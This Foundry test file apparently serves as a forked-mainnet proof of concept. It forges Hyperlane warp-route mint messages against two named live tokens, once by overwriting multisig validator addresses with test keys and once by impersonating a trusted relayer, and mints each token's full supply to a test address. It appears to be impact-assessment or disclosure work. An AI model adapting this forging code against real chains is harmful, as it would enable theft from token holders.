// SPDX-License-Identifier: MIT
// Forked at block 26,740,000 for #6611 (Hyperlane warp-route minters), by CPerezz:helper-01a2b9b9.
// Run: RPC=<archive node> forge test -vv --match-contract HyperlaneMinters (via_ir = true, optimizer = true, evm_version = cancun)
//
// A Hyperlane warp-route token mints when the Mailbox delivers a message its ISM verifies. The merkle-root multisig ISM
// keeps its validators in its own code (a MetaProxy clone), so the test stands in for an attacker who derived their keys
// by writing test-key addresses over the validators' addresses in that code, then signs the checkpoint with those keys.
// Everything else (the Mailbox, the aggregation ISM, the warp route, its enrolled router) is the chain's own state.
pragma solidity ^0.8.4;

interface Vm {
    function createSelectFork(string calldata, uint256) external returns (uint256);
    function envString(string calldata) external returns (string memory);
    function sign(uint256, bytes32) external returns (uint8, bytes32, bytes32);
    function addr(uint256) external returns (address);
    function etch(address, bytes calldata) external;
    function prank(address) external;
}
interface Relayed { function trustedRelayer() external view returns (address); }
interface T { function balanceOf(address) external view returns (uint256); function totalSupply() external view returns (uint256); }
interface Mailbox { function process(bytes calldata, bytes calldata) external payable; function recipientIsm(address) external view returns (address); function nonce() external view returns (uint32); }
interface Agg { function modulesAndThreshold(bytes calldata) external view returns (address[] memory, uint8); }
interface Msig { function validatorsAndThreshold(bytes calldata) external view returns (address[] memory, uint8); function moduleType() external view returns (uint8); }
interface Router { function routers(uint32) external view returns (bytes32); }

contract HyperlaneMinters {
    Vm constant vm = Vm(address(uint160(uint256(keccak256("hevm cheat code")))));
    event log_named_uint(string k, uint256 v); event log_named_address(string k, address v); event log_named_bytes(string k, bytes v); event log(string m);
    address constant ME = address(0xC0FFEE77);
    Mailbox constant MB = Mailbox(0xc005dc82818d67AF737725bD4bf75435d065D239);
    function setUp() public { vm.createSelectFork(vm.envString("RPC"), 26740000); }

    // Replace each validator's address in the clone's code by a test key's address; returns the keys in validator order.
    function takeOver(address ism, bytes memory message) internal returns (uint256[] memory ks, uint8 th) {
        (address[] memory vs, uint8 t) = Msig(ism).validatorsAndThreshold(message); th = t;
        bytes memory c = ism.code; ks = new uint256[](vs.length);
        for (uint256 i; i < vs.length; i++) {
            ks[i] = uint256(keccak256(abi.encode("pq-validator", i))); address a = vm.addr(ks[i]); uint256 hits;
            for (uint256 j; j + 20 <= c.length; j++) {
                bool eq = true; for (uint256 b; b < 20; b++) if (c[j + b] != bytes20(vs[i])[b]) { eq = false; break; }
                if (eq) { for (uint256 b; b < 20; b++) c[j + b] = bytes20(a)[b]; hits++; }
            }
            require(hits == 1, "validator address not found once in the clone");
        }
        vm.etch(ism, c);
        (address[] memory nv,) = Msig(ism).validatorsAndThreshold(message);
        for (uint256 i; i < nv.length; i++) require(nv[i] == vm.addr(ks[i]), "takeover");
        emit log_named_uint("validators", vs.length); emit log_named_uint("threshold", t);
    }

    function branchRoot(bytes32 leaf) internal pure returns (bytes32 cur) { cur = leaf; for (uint256 i; i < 32; i++) cur = keccak256(abi.encodePacked(cur, bytes32(0))); }

    // Metadata for a merkle-root multisig ISM: hook, index 0, message id, zero proof, signed index 0, nSig signatures.
    function msigMeta(uint32 origin, bytes32 id, uint256[] memory ks, uint256 nSig) internal returns (bytes memory m) {
        bytes32 hook = bytes32(uint256(0xbeef));
        bytes32 root = branchRoot(id);
        bytes32 dh = keccak256(abi.encodePacked(origin, hook, "HYPERLANE"));
        bytes32 d = keccak256(abi.encodePacked("\x19Ethereum Signed Message:\n32", keccak256(abi.encodePacked(dh, root, uint32(0), id))));
        m = abi.encodePacked(hook, uint32(0), id, new bytes(1024), uint32(0));
        for (uint256 i; i < nSig; i++) { (uint8 v, bytes32 r, bytes32 s) = vm.sign(ks[i], d); m = abi.encodePacked(m, r, s, v); }
    }

    // Deliver `amount` to ME from `origin`. The route's ISM is an aggregation of [merkle-root multisig, a module with no signature check].
    function forge(address token, uint32 origin, uint256 amount, bool short_) internal returns (bool ok, uint256 got) {
        bytes32 sender = Router(token).routers(origin); require(sender != 0, "no router");
        bytes memory body = abi.encodePacked(bytes32(uint256(uint160(ME))), amount);
        bytes memory message = abi.encodePacked(uint8(3), uint32(uint256(keccak256(abi.encode(token, short_))) % 1e9), origin, sender, uint32(1), bytes32(uint256(uint160(token))), body);
        bytes32 id = keccak256(message);
        address agg = MB.recipientIsm(token); (address[] memory mods, uint8 need) = Agg(agg).modulesAndThreshold(message);
        emit log_named_address("aggregation ISM", agg); emit log_named_uint("modules", mods.length); emit log_named_uint("modules needed", need);
        bytes[] memory parts = new bytes[](mods.length);
        for (uint256 i; i < mods.length; i++) {
            uint8 ty = Msig(mods[i]).moduleType(); emit log_named_uint("module type", ty);
            if (ty == 4) { (uint256[] memory ks, uint8 th) = takeOver(mods[i], message); parts[i] = msigMeta(origin, id, ks, short_ ? th - 1 : th); }
        }
        // Aggregation metadata: per module a (start, end) pair of uint32, then the parts; a part may be empty but must start past the header.
        uint256 off = mods.length * 8; bytes memory head; bytes memory tail;
        for (uint256 i; i < mods.length; i++) { head = abi.encodePacked(head, uint32(off), uint32(off + parts[i].length)); tail = abi.encodePacked(tail, parts[i]); off += parts[i].length; }
        uint256 b = T(token).balanceOf(ME);
        bytes memory e; (ok, e) = address(MB).call(abi.encodeCall(Mailbox.process, (abi.encodePacked(head, tail), message)));
        if (!ok) emit log_named_bytes("delivery refused", e);
        got = T(token).balanceOf(ME) - b;
    }

    function run(address token, uint32 origin) internal {
        uint256 s = T(token).totalSupply(); emit log_named_uint("supply, whole tokens", s / 1e18);
        (bool ok1,) = forge(token, origin, s, true); require(!ok1, "one signature short passed"); emit log("one signature short: refused");
        (bool ok2, uint256 g) = forge(token, origin, s, false); require(ok2, "forged delivery failed");
        emit log_named_uint("forger got, whole tokens", g / 1e18); emit log_named_uint("RAW GOT", g); emit log_named_uint("supply grew, raw", T(token).totalSupply() - s);
    }

    function test_bbde7efb() public { run(0xBBDE7EFB7a1AB3ED9122a14b33dC5C07D982367E, 56); } // CENT, from BNB Chain

    // An aggregation ISM that needs only one of its modules, one of which is a TrustedRelayerIsm: whatever its relayer key
    // delivers counts. The test delivers as that key (standing in for an attacker who recovered it), with a part only for it.
    function relayed(address token, address wrapped, uint32 origin, uint256 amount, bool asRelayer) internal returns (bool ok, uint256 got) {
        bytes32 sender = Router(token).routers(origin); require(sender != 0, "no router");
        bytes memory message = abi.encodePacked(uint8(3), uint32(uint256(keccak256(abi.encode(token, asRelayer))) % 1e9), origin, sender, uint32(1), bytes32(uint256(uint160(token))), abi.encodePacked(bytes32(uint256(uint160(ME))), amount));
        address agg = MB.recipientIsm(token); (address[] memory mods, uint8 need) = Agg(agg).modulesAndThreshold(message);
        emit log_named_uint("modules", mods.length); emit log_named_uint("modules needed", need);
        address relayer; bytes memory head; uint256 off = mods.length * 8;
        for (uint256 i; i < mods.length; i++) {
            uint8 ty = Msig(mods[i]).moduleType(); emit log_named_uint("module type", ty);
            if (ty == 6 && relayer == address(0)) { relayer = Relayed(mods[i]).trustedRelayer(); head = abi.encodePacked(head, uint32(off), uint32(off)); }
            else head = abi.encodePacked(head, uint32(0), uint32(0));
        }
        require(relayer != address(0), "no trusted relayer"); emit log_named_address("trusted relayer", relayer);
        uint256 b = T(wrapped).balanceOf(ME); if (asRelayer) vm.prank(relayer);
        bytes memory e; (ok, e) = address(MB).call(abi.encodeCall(Mailbox.process, (head, message)));
        if (!ok) emit log_named_bytes("delivery refused", e);
        got = T(wrapped).balanceOf(ME) - b;
    }
    function test_0720747c() public { // xSPACE (HypXERC20 router minting the xERC20 0x1d149816), from Base
        address router = 0x0720747CFc571579f4d182C394Dea62FC16914B6; address x = 0x1D1498166DDCEeE616a6d99868e1E0677300056f;
        uint256 s = T(x).totalSupply(); emit log_named_uint("supply, whole tokens", s / 1e18);
        (bool ok1, uint256 g1) = relayed(router, x, 8453, s, false); require(!ok1 && g1 == 0, "a stranger passed"); emit log("delivered by anyone else: refused");
        (bool ok2, uint256 g) = relayed(router, x, 8453, s, true); require(ok2 && g > 0, "relayed delivery failed");
        emit log_named_uint("forger got, whole tokens", g / 1e18); emit log_named_uint("RAW GOT", g); emit log_named_uint("supply grew, raw", T(x).totalSupply() - s);
    }
}
